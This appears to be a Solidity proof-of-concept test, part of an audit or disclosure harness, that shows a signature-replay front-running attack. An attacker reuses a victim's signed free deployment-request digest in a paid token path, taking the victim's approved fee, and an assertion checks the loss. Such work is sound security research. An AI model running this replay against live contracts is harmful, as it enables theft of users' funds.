// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_432_L04b1b2_r4 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant FEE_WALLET = address(0xFEE);
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant COST = 100e18;

    address victim;

    function _ownerConfig() private {
        // Normal, documented owner configuration only.
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApproveVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _signDeployment(bytes32 projectId, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("victim_loss", COST_PLACEHOLDER);

        _ownerConfig();
        _fundAndApproveVictim();

        bytes32 projectId = keccak256("replay-project");
        string memory proposal = "proposal";
        string memory url = "server";
        // Victim signs a free deployment-request digest (intended for a relayer).
        bytes memory sig = _signDeployment(projectId, proposal, url);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker front-runs the victim's signed request by replaying the same
        // EIP712 digest into the paid createAgentWithTokenWithSig path.
        vm.prank(ATTACKER);
        blueprint.createAgentWithTokenWithSig(
            projectId, proposal, address(0), url, address(mockToken), sig
        );

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 victimDelta = victimBefore - victimAfter;

        assertEq(victimDelta, COST, "victim did not lose exact fee");
    }
}
